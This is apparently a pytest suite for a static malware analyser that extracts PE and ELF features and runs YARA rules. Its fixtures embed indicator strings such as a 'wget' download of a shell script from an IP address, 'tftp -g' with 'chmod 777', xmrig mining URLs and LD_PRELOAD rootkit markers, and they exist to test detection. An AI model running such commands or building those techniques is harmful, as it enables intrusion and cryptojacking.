import glob
import os

import numpy as np
import pytest

from secbox.static import analyzer, elf_features, opcodes, pe_ember, yara_scan

ROOT = os.path.dirname(os.path.dirname(__file__))
PE_FILES = sorted(glob.glob(os.path.join(ROOT, "data/pe-test/*.exe")))
ELF_DIR = os.path.join(ROOT, "data/labeled-elfs/benignware")
ELF_FILES = sorted(glob.glob(os.path.join(ELF_DIR, "*")))[:25]


def fake_elf(*strings: bytes) -> bytes:
    """ELF magic + padding + strings: enough for string-based YARA rules."""
    return b"\x7fELF\x02\x01\x01" + b"\x00" * 57 + b"\x00".join(strings) + b"\x00" * 64


# ------------------------------------------------------------------ PE


def test_ember_dims_add_up():
    assert sum(n for _, n in pe_ember.BLOCKS) == pe_ember.DIM == 2381


@pytest.mark.skipif(not PE_FILES, reason="no test PE files")
@pytest.mark.parametrize("path", PE_FILES)
def test_pe_vector(path):
    v, raw = pe_ember.extract(open(path, "rb").read())
    assert v.shape == (2381,) and np.isfinite(v).all()
    assert raw["parsed"] and raw["header"]["coff"]["machine"] in {"I386", "AMD64", "ARM64"}
    sl = pe_ember.block_slices()
    assert abs(v[sl["byte_histogram"]].sum() - 1) < 1e-4
    assert abs(v[sl["byte_entropy"]].sum() - 1) < 1e-4


def test_pe_garbage_does_not_crash():
    v, raw = pe_ember.extract(b"MZ" + os.urandom(3000))
    assert v.shape == (2381,) and not raw["parsed"]


def test_ember_entry_name_quirk_preserved():
    # EMBER hashes the entry section name character by character
    a = pe_ember._hash(50, list(".text"))
    b = pe_ember._hash(50, [".text"])
    assert not np.allclose(a, b)


# ------------------------------------------------------------------ ELF


def test_elf_dims_add_up():
    assert sum(n for _, n in elf_features.BLOCKS) == elf_features.DIM


@pytest.mark.skipif(not ELF_FILES, reason="no ELF dataset")
@pytest.mark.parametrize("path", ELF_FILES)
def test_elf_vector(path):
    v, raw = elf_features.extract(open(path, "rb").read())
    assert v.shape == (elf_features.DIM,) and np.isfinite(v).all()
    assert raw["parsed"] and raw["opcodes"]["supported"]
    # opcode classifier should understand almost everything
    cc = raw["opcodes"]["class_counts"]
    assert cc.get("other", 0) / raw["opcodes"]["instructions"] < 0.03


def test_elf_garbage_does_not_crash():
    v, _ = elf_features.extract(os.urandom(5000))
    assert v.shape == (elf_features.DIM,)


def test_opcode_classes_cross_arch():
    assert opcodes.classify("syscall", "x86") == opcodes.IDX["syscall"]
    assert opcodes.classify("svc", "arm") == opcodes.IDX["syscall"]
    assert opcodes.classify("syscall", "mips") == opcodes.IDX["syscall"]
    assert opcodes.classify("rdtsc", "x86") == opcodes.IDX["sysinfo"]
    assert opcodes.classify("cpuid", "x86") == opcodes.IDX["sysinfo"]
    assert opcodes.classify("aesenc", "x86") == opcodes.IDX["crypto"]
    assert opcodes.classify("aese", "arm") == opcodes.IDX["crypto"]
    assert opcodes.classify("moveq", "arm") == opcodes.IDX["mov"]   # condition code stripped
    assert opcodes.classify("ldr.w", "arm") == opcodes.IDX["mov"]   # Thumb width suffix
    assert opcodes.classify("bl", "arm") == opcodes.IDX["call"]
    assert opcodes.classify("jal", "mips") == opcodes.IDX["call"]


def test_linux_iocs_counted():
    _, raw = elf_features.extract(fake_elf(b"wget http://1.2.3.4/x.sh", b"stratum+tcp://pool:3333",
                                           b"/.dockerenv check"))
    io = raw["linux_iocs"]
    assert io["urls"] >= 1 and io["ipv4"] >= 1 and io["miner"] >= 1 and io["sandbox_probe"] >= 1


# ------------------------------------------------------------------ YARA (true positives)


def _rules(data):
    return {h["rule"] for h in yara_scan.scan(data)}


def test_yara_sandbox_probe():
    assert "SECBOX_Container_Sandbox_Probe" in _rules(
        fake_elf(b"/.dockerenv", b"/proc/1/cgroup", b"TracerPid", b"QEMU"))


def test_yara_ld_preload_rootkit():
    assert "SECBOX_LD_PRELOAD_Rootkit" in _rules(
        fake_elf(b"/etc/ld.so.preload", b"readdir64", b"dlsym"))


def test_yara_fileless():
    assert "SECBOX_Fileless_Memfd_Exec" in _rules(fake_elf(b"memfd_create", b"/proc/self/fd/%d"))


def test_yara_io_uring():
    assert "SECBOX_IoUring_Syscall_Evasion" in _rules(fake_elf(b"io_uring_setup", b"io_uring_enter"))


def test_yara_miner():
    assert "SECBOX_Cryptominer" in _rules(fake_elf(b"stratum+tcp://x:1", b"xmrig"))


def test_yara_botnet():
    assert "SECBOX_IoT_Botnet_Downloader" in _rules(
        fake_elf(b"wget http://x/a", b"tftp -g", b"chmod 777"))


def test_yara_benign_text_is_quiet():
    assert not _rules(fake_elf(b"hello world", b"usage: ls [OPTION]... [FILE]..."))


# ------------------------------------------------------------------ analyzer


@pytest.mark.skipif(not PE_FILES, reason="no test PE files")
def test_analyzer_pe_report():
    rep, vec = analyzer.analyze_file(PE_FILES[0])
    assert rep["file"]["type"] == "pe" and vec.shape == (2381,)
    assert len(rep["file"]["hash"]["sha256"]) == 64
    assert "yara" in rep and "suspicious_api_groups" in rep["pe"]


def test_analyzer_unknown_format():
    rep, vec = analyzer.analyze_bytes(b"just text " * 20, "x.txt")
    assert rep["file"]["type"] == "unknown" and vec is None
